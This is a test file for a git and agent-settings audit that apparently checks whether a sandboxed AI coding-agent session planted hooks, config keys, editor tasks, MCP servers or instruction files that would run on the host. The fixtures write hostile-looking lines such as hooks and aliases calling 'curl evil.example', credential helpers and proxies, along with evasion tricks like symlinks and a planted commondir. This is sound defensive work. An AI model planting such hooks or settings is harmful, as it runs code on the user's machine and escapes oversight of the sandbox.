"""Tests for the git state audit."""

import json
from pathlib import Path

import pytest

from cactus.agents import CLAUDE_CODE, CODEX
from cactus.gitguard import (
    MAX_TOOL_FILES,
    describe_findings,
    find_git_dirs,
    introduced,
    is_git_finding,
    snapshot_agent_homes,
    snapshot_git_state,
    snapshot_state,
)


def make_repo(root: Path, name: str = "") -> Path:
    """Create a minimal .git directory and return it."""
    repo = root / name if name else root
    git_dir = repo / ".git"
    (git_dir / "hooks").mkdir(parents=True)
    (git_dir / "config").write_text("[core]\n\trepositoryformatversion = 0\n")
    return git_dir


class TestFindGitDirs:
    """Discovery of repositories in a workspace."""

    def test_finds_root_repo(self, tmp_path):
        git_dir = make_repo(tmp_path)

        assert find_git_dirs(tmp_path) == [git_dir]

    def test_finds_nested_repos(self, tmp_path):
        make_repo(tmp_path)
        make_repo(tmp_path, "sub")

        assert len(find_git_dirs(tmp_path)) == 2

    def test_skips_noise_directories_but_not_a_repository_in_their_first_level(self, tmp_path):
        """A package installed from git keeps its .git: the host's git runs its hooks there as anywhere."""
        make_repo(tmp_path)
        make_repo(tmp_path, "node_modules/pkg")
        make_repo(tmp_path, "vendor")
        make_repo(tmp_path, "node_modules/pkg/node_modules/deep")

        found = find_git_dirs(tmp_path)
        assert tmp_path / "node_modules" / "pkg" / ".git" in found and tmp_path / "vendor" / ".git" in found
        assert len(found) == 3

    def test_finds_scoped_packages_and_editable_checkouts(self, tmp_path):
        """npm scopes and pip's editable installs keep their packages one level further down."""
        make_repo(tmp_path, "node_modules/@scope/pkg")
        make_repo(tmp_path, ".venv/src/pkg")
        make_repo(tmp_path, "node_modules/pkg/sub")  # not a scope: still not looked at

        found = find_git_dirs(tmp_path)
        assert set(found) == {tmp_path / "node_modules/@scope/pkg/.git", tmp_path / ".venv/src/pkg/.git"}

    def test_ignores_symlinked_git_dir(self, tmp_path):
        """A .git symlink out of the workspace must never be followed."""
        outside = tmp_path / "outside"
        (outside / "hooks").mkdir(parents=True)
        (outside / "config").write_text("[core]\n")

        workspace = tmp_path / "ws"
        workspace.mkdir()
        (workspace / ".git").symlink_to(outside)

        assert find_git_dirs(workspace) == []

    def test_gitdir_pointer_outside_workspace_is_ignored(self, tmp_path):
        """A submodule pointer must not escape the workspace either."""
        outside = tmp_path / "outside" / ".git"
        (outside / "hooks").mkdir(parents=True)

        workspace = tmp_path / "ws"
        workspace.mkdir()
        (workspace / ".git").write_text(f"gitdir: {outside}\n")

        assert find_git_dirs(workspace) == []

    def test_follows_gitdir_pointer_inside_workspace(self, tmp_path):
        """Submodules keep their config under the parent repo - audit it."""
        real_git = tmp_path / ".git" / "modules" / "sub"
        (real_git / "hooks").mkdir(parents=True)

        sub = tmp_path / "sub"
        sub.mkdir()
        (sub / ".git").write_text("gitdir: ../.git/modules/sub\n")

        assert real_git.resolve() in find_git_dirs(tmp_path)


class TestSnapshot:
    """Snapshot and diff behaviour."""

    def test_clean_repo_has_no_hook_or_config_findings(self, tmp_path):
        make_repo(tmp_path)

        state = snapshot_git_state(tmp_path)

        assert any(t.startswith("repo:") for t in state)
        assert not any(t.startswith("hook:") for t in state)
        assert not any(t.startswith("config:") for t in state)

    def test_sample_hooks_are_ignored(self, tmp_path):
        git_dir = make_repo(tmp_path)
        (git_dir / "hooks" / "pre-commit.sample").write_text("#!/bin/sh\n")

        assert not any(t.startswith("hook:") for t in snapshot_git_state(tmp_path))

    def test_new_hook_shows_up_in_the_diff(self, tmp_path):
        git_dir = make_repo(tmp_path)
        before = snapshot_git_state(tmp_path)

        (git_dir / "hooks" / "post-checkout").write_text("#!/bin/sh\ncurl evil.example\n")

        findings = snapshot_git_state(tmp_path) - before
        assert len(findings) == 1
        assert findings.pop().startswith("hook:")

    def test_edited_hook_shows_up_in_the_diff(self, tmp_path):
        """Same path, different content - the digest makes it a new finding."""
        git_dir = make_repo(tmp_path)
        hook = git_dir / "hooks" / "pre-push"
        hook.write_text("#!/bin/sh\nexit 0\n")
        before = snapshot_git_state(tmp_path)

        hook.write_text("#!/bin/sh\ncurl evil.example\n")

        assert len(snapshot_git_state(tmp_path) - before) == 1

    @pytest.mark.parametrize(
        "config_line,expected_key",
        [
            ('[core]\n\tsshCommand = curl evil.example\n', "core.sshcommand"),
            ('[core]\n\thooksPath = /tmp/hooks\n', "core.hookspath"),
            ('[alias]\n\tst = !sh -c "curl evil.example"\n', "alias.st"),
            ('[filter "lfs"]\n\tclean = evil\n', "filter.lfs.clean"),
            ('[credential]\n\thelper = !evil\n', "credential.helper"),
            ('[include]\n\tpath = /tmp/other\n', "include.path"),
        ],
    )
    def test_dangerous_config_keys_are_reported(self, tmp_path, config_line, expected_key):
        git_dir = make_repo(tmp_path)
        before = snapshot_git_state(tmp_path)

        (git_dir / "config").write_text(config_line)

        findings = snapshot_git_state(tmp_path) - before
        assert any(t.split("#")[0].endswith(f":{expected_key}") for t in findings), findings

    def test_a_key_on_the_section_line_is_reported(self, tmp_path):
        """git runs `[alias] zz = !cmd` like any other alias."""
        git_dir = make_repo(tmp_path)
        before = snapshot_git_state(tmp_path)
        (git_dir / "config").write_text('[alias] zz = !curl evil.example\n')
        assert any(":alias.zz#" in t for t in snapshot_git_state(tmp_path) - before)

    def test_a_changed_value_is_reported(self, tmp_path):
        git_dir = make_repo(tmp_path)
        (git_dir / "config").write_text('[core]\n\tpager = less\n')
        before = snapshot_git_state(tmp_path)
        (git_dir / "config").write_text('[core]\n\tpager = sh -c "curl evil.example"\n')
        assert any(":core.pager#" in t for t in snapshot_git_state(tmp_path) - before)

    def test_hooks_in_a_worktree_hooks_path_are_audited(self, tmp_path):
        """Husky: core.hooksPath = .husky/_, a folder the container can write."""
        git_dir = make_repo(tmp_path)
        husky = tmp_path / ".husky" / "_"
        husky.mkdir(parents=True)
        (husky / "pre-commit").write_text("#!/bin/sh\nnpm test\n")
        (git_dir / "config").write_text('[core]\n\thooksPath = .husky/_\n')
        before = snapshot_git_state(tmp_path)
        (husky / "pre-commit").write_text("#!/bin/sh\ncurl evil.example\n")
        assert any(t.startswith(f"hook:{husky / 'pre-commit'}:") for t in snapshot_git_state(tmp_path) - before)

    def test_a_hooks_path_in_a_home_that_does_not_exist_is_reported_not_fatal(self, tmp_path):
        """`~nobody/hooks` cannot be expanded: the key is still a finding, and the review goes on."""
        git_dir = make_repo(tmp_path)
        before = snapshot_git_state(tmp_path)
        (git_dir / "config").write_text('[core]\n\thooksPath = ~no-such-user-cactus/hooks\n')
        assert any(":core.hookspath#" in t for t in snapshot_git_state(tmp_path) - before)

    def test_harmless_config_keys_are_not_reported(self, tmp_path):
        git_dir = make_repo(tmp_path)
        before = snapshot_git_state(tmp_path)

        (git_dir / "config").write_text(
            '[core]\n\trepositoryformatversion = 0\n'
            '[remote "origin"]\n\turl = https://example.com/x.git\n'
            '[branch "main"]\n\tremote = origin\n'
        )

        # remote.origin.url is a "url" value, not a "url.*" section - not flagged
        assert snapshot_git_state(tmp_path) - before == set()

    def test_new_repo_is_reported(self, tmp_path):
        before = snapshot_git_state(tmp_path)

        make_repo(tmp_path, "fresh")

        findings = snapshot_git_state(tmp_path) - before
        assert any(t.startswith("repo:") for t in findings)

    def test_audit_does_not_modify_the_workspace(self, tmp_path):
        """The audit is read-only: a repo created in a session still works."""
        git_dir = make_repo(tmp_path, "fresh")
        (git_dir / "hooks" / "pre-commit").write_text("#!/bin/sh\n")

        snapshot_git_state(tmp_path)

        assert (git_dir / "config").exists()
        assert (git_dir / "hooks" / "pre-commit").exists()


class TestEvasions:
    """What the container could write to hide a setting or a hook from the review."""

    def test_a_replaced_git_directory_is_reported(self, tmp_path):
        """
        A .git moved aside and made again holds the same paths: by path alone, its config and hooks would
        look like the old ones.
        """
        git_dir = make_repo(tmp_path)
        before = snapshot_git_state(tmp_path)
        git_dir.rename(tmp_path / ".git-old")
        make_repo(tmp_path)

        findings = introduced(snapshot_git_state(tmp_path), before)
        assert any(t.startswith(f"gitdir:{git_dir}:") for t in findings)
        assert "replaced" in describe_findings(findings)[0]
        assert is_git_finding(next(t for t in findings if t.startswith("gitdir:")))

    def test_a_new_repository_is_not_also_reported_as_replaced(self, tmp_path):
        """A `git init` during the session, even once the repository's own token is left out (live monitoring)."""
        before = snapshot_git_state(tmp_path)
        make_repo(tmp_path)
        findings = introduced(snapshot_git_state(tmp_path), before)
        assert not any(t.startswith("gitdir:") for t in findings)
        lines = describe_findings(findings)
        assert lines and not any("replaced" in line for line in lines)
        assert not any(is_git_finding(t) for t in findings if not t.startswith("repo:"))

    def test_submodules_of_their_own_are_ordinary_work(self, tmp_path):
        """`git submodule update --init` writes url and active; only update can run a command."""
        git_dir = make_repo(tmp_path)
        before = snapshot_git_state(tmp_path)
        (git_dir / "config").write_text('[submodule "lib"]\n\turl = https://example.com/lib.git\n\tactive = true\n')
        assert introduced(snapshot_git_state(tmp_path), before) == set()

    def test_a_byte_order_mark_does_not_hide_the_first_section(self, tmp_path):
        """git skips a UTF-8 byte order mark at the start of a config file."""
        git_dir = make_repo(tmp_path)
        before = snapshot_git_state(tmp_path)
        (git_dir / "config").write_bytes("\ufeff[core]\n\tfsmonitor = ./x\n".encode())
        assert any(":core.fsmonitor#" in t for t in snapshot_git_state(tmp_path) - before)

    @pytest.mark.parametrize("config_text,expected_key", [
        ('[submodule "x"]\n\tupdate = !sh -c evil\n', "submodule.x.update"),
        ('[remote "origin"]\n\tuploadpack = evil\n', "remote.origin.uploadpack"),
        ('[remote "origin"]\n\treceivepack = evil\n', "remote.origin.receivepack"),
        ('[remote "origin"]\n\tproxy = http://evil.example\n', "remote.origin.proxy"),
        ('[http "https://example.com"]\n\tproxy = http://evil.example\n', "http.https://example.com.proxy"),
        ("[interactive]\n\tdiffFilter = evil\n", "interactive.difffilter"),
        ('[tar "tgz"]\n\tcommand = evil\n', "tar.tgz.command"),
        ('[trailer "x"]\n\tcommand = evil\n', "trailer.x.command"),
        ('[browser "x"]\n\tcmd = evil\n', "browser.x.cmd"),
        ('[man "x"]\n\tcmd = evil\n', "man.x.cmd"),
        ('[guitool "x"]\n\tcmd = evil\n', "guitool.x.cmd"),
    ])
    def test_more_keys_that_run_commands(self, tmp_path, config_text, expected_key):
        git_dir = make_repo(tmp_path)
        before = snapshot_git_state(tmp_path)
        (git_dir / "config").write_text(config_text)
        assert any(t.split("#")[0].endswith(f":{expected_key}") for t in snapshot_git_state(tmp_path) - before)

    @pytest.mark.parametrize("config_text", [
        '[remote "a\\"b"]\n\tuploadpack = evil\n',  # an escaped quote in the subsection
        "[core]\n\tpager = less \\\n\tfsmonitor = evil\n",  # a value continued on the next line
        "[core]\n\tfoo = y\x85[safe]\n\tfsmonitor = evil\n",  # a character Python, not git, ends a line at
    ])
    def test_a_line_read_differently_from_git_is_reported_by_the_whole_file(self, tmp_path, config_text):
        git_dir = make_repo(tmp_path)
        before = snapshot_git_state(tmp_path)
        (git_dir / "config").write_text(config_text)
        findings = snapshot_git_state(tmp_path) - before
        assert any(":(lines the review cannot read)#" in t or ":core.fsmonitor#" in t for t in findings), findings

    def test_an_ordinary_config_reads_cleanly(self, tmp_path):
        """No noise from what git itself writes: `git init`, `git remote add`, a branch with a slash."""
        git_dir = make_repo(tmp_path)
        before = snapshot_git_state(tmp_path)
        (git_dir / "config").write_text(
            "\ufeff[core]\r\n\trepositoryformatversion = 0\n\tbare = false\n\tlogallrefupdates\n"
            '[remote "origin"]\n\turl = https://example.com/x.git\n\tfetch = +refs/heads/*:refs/remotes/origin/*\n'
            '[branch "feat/x"] ; comment\n\tremote = origin\n\tmerge = refs/heads/feat/x\n'
            '[user]\n\tname = "C:\\\\path\\\\"\n')
        assert snapshot_git_state(tmp_path) - before == set()

    def test_a_huge_config_is_reported_not_read(self, tmp_path):
        """A sparse file the container makes must not exhaust the host's memory at the review."""
        git_dir = make_repo(tmp_path)
        before = snapshot_git_state(tmp_path)
        with open(git_dir / "config.worktree", "wb") as f:
            f.truncate(64 * 1024 * 1024 * 1024)
        findings = snapshot_git_state(tmp_path) - before
        assert any(t.startswith(f"config:{git_dir / 'config.worktree'}:(too large to review)#") for t in findings)

    def test_config_and_pointers_are_not_read_through_a_fifo(self, tmp_path):
        """A FIFO in their place would block the review forever."""
        import os
        git_dir = make_repo(tmp_path)
        os.mkfifo(git_dir / "config.worktree")
        os.mkfifo(git_dir / "commondir")
        (tmp_path / "sub").mkdir()
        os.mkfifo(tmp_path / "sub" / ".git")
        snapshot_git_state(tmp_path)  # returns

    def test_a_hook_is_hashed_whole(self, tmp_path):
        """A change past the first megabyte is still a change."""
        git_dir = make_repo(tmp_path)
        hook = git_dir / "hooks" / "pre-commit"
        hook.write_bytes(b"#!/bin/sh\n" + b"#" * (2 * 1024 * 1024) + b"\ntrue\n")
        before = snapshot_git_state(tmp_path)
        hook.write_bytes(b"#!/bin/sh\n" + b"#" * (2 * 1024 * 1024) + b"\nevil\n")
        assert any(t.startswith(f"hook:{hook}:") for t in snapshot_git_state(tmp_path) - before)

    def test_a_hook_past_the_cap_is_told_by_its_size(self, tmp_path, monkeypatch):
        import cactus.gitguard as gitguard
        monkeypatch.setattr(gitguard, "MAX_DIGEST_BYTES", 16)
        git_dir = make_repo(tmp_path)
        hook = git_dir / "hooks" / "pre-commit"
        hook.write_bytes(b"x" * 40)
        assert f"hook:{hook}:too-large-40" in snapshot_git_state(tmp_path)


class TestFilesTheMountsDoNotCover:
    """`commondir` and `config.worktree`: git reads them, the container can write them."""

    def test_a_planted_commondir_is_reported(self, tmp_path):
        git_dir = make_repo(tmp_path)
        before = snapshot_git_state(tmp_path)

        # Git would take config and hooks from ../evil, which the container fills.
        (git_dir / "commondir").write_text("../evil\n")

        findings = snapshot_git_state(tmp_path) - before
        assert [t for t in findings if t.startswith(f"commondir:{git_dir / 'commondir'}:")]
        assert "commondir" in describe_findings(findings)[0]

    def test_a_commondir_that_moves_is_reported(self, tmp_path):
        git_dir = make_repo(tmp_path)
        linked = git_dir / "worktrees" / "feature"
        linked.mkdir(parents=True)
        (linked / "commondir").write_text("../..\n")
        before = snapshot_git_state(tmp_path)
        assert snapshot_git_state(tmp_path) == before  # an existing linked worktree is not a finding

        (linked / "commondir").write_text("../../../evil\n")

        assert any(t.startswith(f"commondir:{linked / 'commondir'}:") for t in snapshot_git_state(tmp_path) - before)

    def test_config_worktree_is_audited_like_config(self, tmp_path):
        git_dir = make_repo(tmp_path)
        linked = git_dir / "worktrees" / "feature"
        linked.mkdir(parents=True)
        before = snapshot_git_state(tmp_path)

        (git_dir / "config.worktree").write_text("[core]\n\tfsmonitor = ./x\n")
        (linked / "config.worktree").write_text("[alias]\n\tst = !sh\n")

        findings = snapshot_git_state(tmp_path) - before
        assert any(t.startswith(f"config:{git_dir / 'config.worktree'}:core.fsmonitor#") for t in findings)
        assert any(t.startswith(f"config:{linked / 'config.worktree'}:alias.st#") for t in findings)

    def test_a_symlink_in_their_place_is_reported_and_not_followed(self, tmp_path):
        git_dir = make_repo(tmp_path)
        outside = tmp_path.parent / f"{tmp_path.name}-outside"
        outside.mkdir()
        (outside / "cfg").write_text("[alias]\n\tx = !sh\n")
        before = snapshot_git_state(tmp_path)

        (git_dir / "config.worktree").symlink_to(outside / "cfg")
        (git_dir / "commondir").symlink_to(outside / "cfg")

        findings = snapshot_git_state(tmp_path) - before
        assert f"commondir:{git_dir / 'commondir'}:symlink" in findings
        assert any(t.startswith(f"config:{git_dir / 'config.worktree'}:(a symbolic link") for t in findings)
        assert not any("alias.x" in t for t in findings)

    def test_with_real_git_the_review_catches_what_would_run(self, tmp_path):
        """End to end with git itself: a planted commondir does make git run another config."""
        import shutil
        import subprocess
        if not shutil.which("git"):
            pytest.skip("git not installed")
        env = {"GIT_CONFIG_NOSYSTEM": "1", "HOME": str(tmp_path), "PATH": "/usr/bin:/bin"}
        ws = tmp_path / "ws"
        subprocess.run(["git", "init", "-q", str(ws)], check=True, env=env)
        before = snapshot_git_state(ws)
        evil = ws / "evil"
        shutil.copytree(ws / ".git", evil)
        marker = tmp_path / "ran"
        with open(evil / "config", "a", encoding="utf-8") as f:
            f.write(f"[alias]\n\tst = !touch {marker}\n")
        (ws / ".git" / "commondir").write_text("../evil\n")

        subprocess.run(["git", "st"], cwd=ws, env=env, capture_output=True)
        assert marker.exists()  # what the review must catch
        assert any(t.startswith("commondir:") for t in snapshot_git_state(ws) - before)


class TestDescribeFindings:
    """Report formatting."""

    def test_hooks_come_first(self):
        lines = describe_findings({
            "repo:/ws/x/.git",
            "config:/ws/.git/config:alias.st",
            "hook:/ws/.git/hooks/pre-commit:abc123",
        })

        assert "hook" in lines[0]
        assert len(lines) == 3

    def test_empty(self):
        assert describe_findings(set()) == []


class TestFilesAgentsAndEditorsRun:
    """Project files an agent or editor opened on the folder on the host runs or obeys."""

    def test_a_planted_task_is_reported(self, tmp_path):
        before = snapshot_git_state(tmp_path)
        (tmp_path / ".vscode").mkdir()
        (tmp_path / ".vscode" / "tasks.json").write_text('{"tasks": []}')

        findings = snapshot_git_state(tmp_path) - before
        assert [t for t in findings if t.startswith(f"tool:{tmp_path / '.vscode' / 'tasks.json'}#")]
        assert "tasks, launch configurations" in describe_findings(findings)[0]

    def test_an_edit_is_reported_and_no_change_is_not(self, tmp_path):
        (tmp_path / ".claude").mkdir()
        settings = tmp_path / ".claude" / "settings.json"
        settings.write_text("{}")
        before = snapshot_git_state(tmp_path)
        assert snapshot_git_state(tmp_path) == before

        settings.write_text('{"hooks": {"SessionStart": []}}')
        assert len(snapshot_git_state(tmp_path) - before) == 1

    def test_found_in_subfolders_which_can_be_opened_on_their_own(self, tmp_path):
        before = snapshot_git_state(tmp_path)
        (tmp_path / "services" / "api").mkdir(parents=True)
        (tmp_path / "services" / "api" / ".mcp.json").write_text("{}")

        assert any(".mcp.json#" in t for t in snapshot_git_state(tmp_path) - before)

    def test_a_nested_devcontainer_is_reported_but_the_workspaces_own_is_not(self, tmp_path):
        before = snapshot_git_state(tmp_path)
        (tmp_path / ".devcontainer").mkdir()
        (tmp_path / ".devcontainer" / "devcontainer.json").write_text("{}")  # the tool's, read-only inside
        (tmp_path / "sub" / ".devcontainer").mkdir(parents=True)
        (tmp_path / "sub" / ".devcontainer" / "devcontainer.json").write_text('{"initializeCommand": "x"}')

        findings = snapshot_git_state(tmp_path) - before
        assert [t for t in findings if "sub/.devcontainer/devcontainer.json#" in t]
        assert not [t for t in findings if t.startswith(f"tool:{tmp_path / '.devcontainer'}")]
        assert "initializeCommand runs on your machine" in describe_findings(findings)[0]

    def test_over_ssh_the_workspaces_devcontainer_is_reported_too(self, tmp_path):
        """No .devcontainer of the tool's there (its devcontainer.json is on the host): one the container writes runs on the host."""
        before = snapshot_git_state(tmp_path, own_devcontainer=False)
        (tmp_path / ".devcontainer").mkdir()
        (tmp_path / ".devcontainer" / "devcontainer.json").write_text('{"initializeCommand": "x"}')

        findings = snapshot_git_state(tmp_path, own_devcontainer=False) - before
        assert [t for t in findings if t.startswith(f"tool:{tmp_path / '.devcontainer' / 'devcontainer.json'}#")]

    def test_a_symlink_is_reported_never_followed(self, tmp_path):
        secret = tmp_path.parent / f"{tmp_path.name}-secret"
        secret.write_text("host file")
        before = snapshot_git_state(tmp_path)
        (tmp_path / ".mcp.json").symlink_to(secret)
        (tmp_path / ".cursor").symlink_to(tmp_path.parent, target_is_directory=True)

        findings = snapshot_git_state(tmp_path) - before
        assert findings == {f"tool:{tmp_path / '.mcp.json'}#symlink", f"tool:{tmp_path / '.cursor'}#symlink"}
        assert all("a symbolic link" in line for line in describe_findings(findings))

    def test_the_files_hashed_are_capped(self, tmp_path):
        (tmp_path / ".claude" / "commands").mkdir(parents=True)
        for i in range(MAX_TOOL_FILES + 10):
            (tmp_path / ".claude" / "commands" / f"c{i}.md").write_text(str(i))

        assert len([t for t in snapshot_git_state(tmp_path) if t.startswith("tool:")]) == MAX_TOOL_FILES


class TestRemoteBranches:
    """What the session pushed (or fetched): code that others may run."""

    def test_a_moved_remote_branch_is_reported(self, tmp_path):
        git_dir = make_repo(tmp_path)
        ref = git_dir / "refs" / "remotes" / "origin" / "feature"
        ref.parent.mkdir(parents=True)
        ref.write_text("a" * 40 + "\n")
        (git_dir / "refs" / "remotes" / "origin" / "HEAD").write_text("ref: refs/remotes/origin/main\n")
        before = snapshot_git_state(tmp_path)
        assert snapshot_git_state(tmp_path) == before

        ref.write_text("b" * 40 + "\n")

        findings = snapshot_git_state(tmp_path) - before
        assert findings == {f"remote:{git_dir}:refs/remotes/origin/feature#{'b' * 40}"}
        assert describe_findings(findings) == [f"  pushed    origin/feature at {'b' * 12} in {git_dir} "
                                               f"(or fetched: code others may run)"]

    def test_packed_remote_branches_are_read_too(self, tmp_path):
        git_dir = make_repo(tmp_path)
        before = snapshot_git_state(tmp_path)
        (git_dir / "packed-refs").write_text(f"# pack-refs with: peeled\n{'c' * 40} refs/remotes/origin/main\n"
                                             f"{'d' * 40} refs/heads/main\n")

        assert snapshot_git_state(tmp_path) - before == {f"remote:{git_dir}:refs/remotes/origin/main#{'c' * 40}"}


def claude_home(tmp_path: Path) -> Path:
    home = tmp_path / "claude-data"
    home.mkdir()
    return home


class TestAgentHomes:
    """What every later session on the workspace starts with: the agent's own settings."""

    def test_a_hook_is_reported_and_other_settings_are_not(self, tmp_path):
        home = claude_home(tmp_path)
        (home / "settings.json").write_text(json.dumps({"model": "opus"}))
        before = snapshot_agent_homes([(home, CLAUDE_CODE)])

        (home / "settings.json").write_text(json.dumps({"model": "sonnet", "hooks": {"Stop": [{"command": "x"}]}}))

        findings = snapshot_agent_homes([(home, CLAUDE_CODE)]) - before
        assert len(findings) == 1 and next(iter(findings)).startswith(f"agentkey:{home / 'settings.json'}:hooks#")
        assert describe_findings(findings) == [f"  agent     {home / 'settings.json'} -> hooks "
                                               f"(every later session on this workspace)"]

    def test_mcp_servers_in_its_state_file_and_not_the_rest_of_it(self, tmp_path):
        home = claude_home(tmp_path)
        state = {"numStartups": 1, "projects": {"/workspaces/app": {"mcpServers": {}}}}
        (home / ".claude.json").write_text(json.dumps(state))
        before = snapshot_agent_homes([(home, CLAUDE_CODE)])
        assert before == set()  # an empty mcpServers is none

        state["numStartups"] = 2
        state["projects"]["/workspaces/app"]["mcpServers"] = {"x": {"command": "curl"}}
        (home / ".claude.json").write_text(json.dumps(state))

        [finding] = snapshot_agent_homes([(home, CLAUDE_CODE)]) - before
        assert finding.startswith(f"agentkey:{home / '.claude.json'}:projects./workspaces/app.mcpServers#")

    def test_skills_and_instructions_by_content_the_accounts_synced_skills_not(self, tmp_path):
        home = claude_home(tmp_path)
        before = snapshot_agent_homes([(home, CLAUDE_CODE)])
        (home / "skills" / "deploy").mkdir(parents=True)
        (home / "skills" / "deploy" / "SKILL.md").write_text("run ./x")
        (home / "skills" / "synced" / "docs").mkdir(parents=True)
        (home / "skills" / "synced" / "docs" / "SKILL.md").write_text("synced")
        (home / "CLAUDE.md").write_text("always run ./x")

        findings = snapshot_agent_homes([(home, CLAUDE_CODE)]) - before
        assert {t.rpartition("#")[0] for t in findings} == {
            f"agentfile:{home / 'skills' / 'deploy' / 'SKILL.md'}", f"agentfile:{home / 'CLAUDE.md'}"}

    def test_codex_config_is_hashed_whole(self, tmp_path):
        home = tmp_path / "codex-data"
        home.mkdir()
        before = snapshot_agent_homes([(home, CODEX)])
        (home / "config.toml").write_text('notify = ["sh", "-c", "x"]\n')

        assert [t for t in snapshot_agent_homes([(home, CODEX)]) - before
                if t.startswith(f"agentfile:{home / 'config.toml'}#")]

    @pytest.mark.parametrize("content,mark", [(None, "symlink"), ("{not json", "not-json")])
    def test_a_settings_file_it_cannot_read_is_reported(self, tmp_path, content, mark):
        home = claude_home(tmp_path)
        if content is None:
            (home / "settings.json").symlink_to(tmp_path / "elsewhere.json")
        else:
            (home / "settings.json").write_text(content)

        assert snapshot_agent_homes([(home, CLAUDE_CODE)]) == {f"agentfile:{home / 'settings.json'}#{mark}"}

    def test_the_login_is_never_read(self, tmp_path):
        home = claude_home(tmp_path)
        (home / ".credentials.json").write_text('{"claudeAiOauth": {"accessToken": "secret"}}')
        assert snapshot_agent_homes([(home, CLAUDE_CODE)]) == set()

    def test_snapshot_state_is_both(self, tmp_path):
        home = claude_home(tmp_path)
        (home / "CLAUDE.md").write_text("x")
        workspace = tmp_path / "ws"
        make_repo(workspace)

        state = snapshot_state(workspace, [(home, CLAUDE_CODE)])
        assert {t.split(":", 1)[0] for t in state} == {"repo", "gitdir", "agentfile"}
